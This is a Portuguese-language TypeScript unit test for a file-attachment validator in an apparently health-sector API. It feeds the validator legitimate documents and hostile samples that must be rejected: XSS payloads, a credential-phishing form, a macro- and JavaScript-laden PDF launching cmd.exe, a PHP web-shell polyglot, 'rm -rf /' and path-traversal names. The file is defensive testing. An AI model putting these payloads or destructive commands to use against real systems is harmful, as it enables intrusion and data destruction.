import assert from "node:assert/strict";
import path from "node:path";
import zlib from "node:zlib";
import { fileURLToPath, pathToFileURL } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const mod = await import(pathToFileURL(path.resolve(__dirname, "../../artifacts/api-server/src/lib/attachment-security.ts")).href);
const { validateAttachment, isAllowedAttachmentName, safeAttachmentName, listZipEntries, canDisplayInline, downloadContentType, ALLOWED_ATTACHMENT_EXTENSIONS } = mod as any;

const ok = (filename: string, buffer: Buffer) => {
  const r = validateAttachment({ filename, buffer });
  assert.equal(r.ok, true, `${filename} deveria ser aceito: ${r.error}`);
  return r;
};
const bad = (filename: string, buffer: Buffer, contains?: string) => {
  const r = validateAttachment({ filename, buffer });
  assert.equal(r.ok, false, `${filename} deveria ser recusado`);
  if (contains) assert.ok(String(r.error).toLowerCase().includes(contains.toLowerCase()), `${filename}: "${r.error}" sem "${contains}"`);
  return r;
};

// ZIP "stored" mínimo para montar DOCX/XLSX de teste.
function makeZip(entries: Array<{ name: string; data: string | Buffer }>): Buffer {
  const locals: Buffer[] = [];
  const centrals: Buffer[] = [];
  let offset = 0;
  for (const e of entries) {
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(e.data);
    const name = Buffer.from(e.name);
    const crc = zlib.crc32(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(data.length, 22); lh.writeUInt16LE(name.length, 26);
    locals.push(lh, name, data);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(data.length, 20); ch.writeUInt32LE(data.length, 24); ch.writeUInt16LE(name.length, 28);
    ch.writeUInt32LE(offset, 42);
    centrals.push(ch, name);
    offset += 30 + name.length + data.length;
  }
  const cd = Buffer.concat(centrals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, eocd]);
}

const ct = { name: "[Content_Types].xml", data: "<Types/>" };

// ── Formatos novos pedidos: todos aceitos quando legítimos ──
const latin = (s: string) => Buffer.from(s, "latin1");
ok("relatorio.html", Buffer.from("<!DOCTYPE html><html><head><style>td{border:1px solid #ccc}</style></head><body><h1>Relatório</h1><table><tr><td>Açúcar</td></tr></table><a href=\"https://sus.gov.br\">link</a></body></html>"));
ok("relatorio.HTM", Buffer.from("<html><body><p>ok</p></body></html>"));
const xlsx = makeZip([ct, { name: "xl/workbook.xml", data: "<workbook/>" }, { name: "xl/worksheets/sheet1.xml", data: "<sheet/>" }]);
assert.equal(listZipEntries(xlsx).length, 3);
assert.equal(ok("planilha.xlsx", xlsx).canonicalMimeType, "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet");
const fdb = Buffer.alloc(4096); fdb[0] = 0x01; fdb.writeUInt16LE(8192, 16); fdb.writeUInt16LE(0x800d, 18);
ok("BANCO.FDB", fdb);
const gdb = Buffer.alloc(4096); gdb[0] = 0x01; gdb.writeUInt16LE(4096, 16); gdb.writeUInt16LE(0x000a, 18);
ok("antigo.gdb", gdb);
for (const m of ["JAN", "FEV", "MAR", "ABR", "MAI", "JUN", "JUL", "AGO", "SET", "OUT", "NOV", "DEZ"]) {
  const r = ok(`BPA2612.${m}`, latin("01#202612#BPA\r\n02 2304400 2612 000001 0301010072 0001\r\nProcedimento José\x1a"));
  assert.equal(r.canonicalMimeType, "text/plain");
}
ok("relatorio.PRN", latin("RELATORIO DE PRODUCAO          PAGINA 1\f\r\nUNIDADE  SAO JOSE     TOTAL 12\r\n"));
// DBF: cabeçalho dBase III com 1 campo
const dbf = Buffer.alloc(65 + 11 + 1);
dbf[0] = 0x03; dbf[1] = 126; dbf[2] = 12; dbf[3] = 9; dbf.writeUInt32LE(1, 4); dbf.writeUInt16LE(65, 8); dbf.writeUInt16LE(11, 10);
Buffer.from("NOME").copy(dbf, 32); dbf[43] = "C".charCodeAt(0); dbf[48] = 10; dbf[64] = 0x0d;
Buffer.from(" JOSE      ").copy(dbf, 65); dbf[76] = 0x1a;
ok("PACIENTE.DBF", dbf);

// Formatos que já existiam continuam aceitos
ok("foto.jpg", Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(2000, 7)]));
ok("tela.png", Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(100, 1)]));
ok("doc.pdf", latin("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n%%EOF"));
ok("texto.txt", Buffer.from("linha 1\nlinha 2\n"));
ok("doc.docx", makeZip([ct, { name: "word/document.xml", data: "<w/>" }]));
const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(1024, 0), Buffer.from("WordDocument", "utf16le")]);
ok("antigo.doc", ole);

// ── Código malicioso embutido: recusado ──
bad("x.html", Buffer.from("<html><script>alert(1)</script></html>"), "script");
bad("x.html", Buffer.from("<img src=x onerror=alert(1)>"), "evento");
bad("x.htm", Buffer.from("<a href=\"&#106;avascript:alert(1)\">x</a>"), "javascript");
bad("x.htm", Buffer.from("<a href=\"java\tscript:alert(1)\">x</a>"));
bad("x.html", Buffer.from("<meta http-equiv=\"refresh\" content=\"0;url=http://mal\">"), "redirecionamento");
bad("x.html", Buffer.from("<iframe src=\"http://mal\"></iframe>"), "embutido");
bad("x.html", Buffer.from("<form action=\"http://mal/roubar\"><input name=senha></form>"), "formulário");
bad("x.html", Buffer.from("<svg><animate onbegin=alert(1)></svg>"), "evento");
bad("macro.xlsx", makeZip([ct, { name: "xl/workbook.xml", data: "<w/>" }, { name: "xl/vbaProject.bin", data: "VBA" }]), "macros");
bad("ole.xlsx", makeZip([ct, { name: "xl/workbook.xml", data: "<w/>" }, { name: "xl/embeddings/oleObject1.bin", data: "x" }]), "embutido");
bad("ax.docx", makeZip([ct, { name: "word/document.xml", data: "<w/>" }, { name: "word/activeX/activeX1.xml", data: "x" }]), "activex");
bad("falso.xlsx", Buffer.from("PK\x03\x04 não é zip de verdade"));
bad("macro.xls", Buffer.concat([ole, Buffer.from("_VBA_PROJECT", "utf16le")]), "macros");
bad("pacote.doc", Buffer.concat([ole, Buffer.from("\u0001Ole10Native", "utf16le")]), "embutido");
bad("js.pdf", latin("%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"), "javascript");
bad("launch.pdf", latin("%PDF-1.4\n<< /S /Launch /F (cmd.exe) >>"), "launch");
bad("anexo.pdf", latin("%PDF-1.4\n<< /EmbeddedFiles 3 0 R >>"), "embutido");
bad("poliglota.jpg", Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(100, 1), Buffer.from("<?php system($_GET['c']); ?>")]), "código");
bad("virus.pdf", Buffer.concat([Buffer.from("MZ"), Buffer.alloc(200, 0x90)]), "executável");
bad("script.JAN", Buffer.from("#!/bin/sh\nrm -rf /\n"), "script");
bad("binario.PRN", Buffer.concat([Buffer.from("abc"), Buffer.alloc(50, 0)]), "binário");
bad("falso.dbf", Buffer.from("isto nao e um dbf de verdade, apenas texto qualquer"), "dbf");
bad("falso.fdb", Buffer.alloc(4096, 0x41), "firebird");
bad("falso.png", Buffer.from("texto"), "assinatura");
bad("programa.exe", Buffer.from("MZ"), "não permitido");
bad("sem_extensao", Buffer.from("x"), "extensão");
bad("vazio.txt", Buffer.alloc(0), "vazio");
assert.equal(validateAttachment({ filename: "grande.txt", buffer: Buffer.alloc(9 * 1024 * 1024, 0x41) }).ok, false);

// ── Nomes, extensões e download seguro ──
for (const e of [".html", ".htm", ".xlsx", ".gdb", ".fdb", ".jan", ".dez", ".prn", ".dbf"]) assert.ok(ALLOWED_ATTACHMENT_EXTENSIONS.includes(e), e);
assert.equal(isAllowedAttachmentName("ARQUIVO.SET"), true);
assert.equal(isAllowedAttachmentName("nota.pdf.exe"), false);
assert.equal(isAllowedAttachmentName("macro.xlsm"), false);
assert.equal(safeAttachmentName("..\\..\\windows\\system32\\a<b>.txt"), "a_b_.txt");
assert.equal(safeAttachmentName("../../etc/passwd"), "passwd");
assert.equal(safeAttachmentName("...oculto.txt"), "oculto.txt");
assert.equal(canDisplayInline("text/html"), false);
assert.equal(canDisplayInline("application/pdf"), true);
assert.equal(downloadContentType("text/html"), "application/octet-stream");

console.log("Teste unitário de segurança dos anexos concluído com sucesso.");
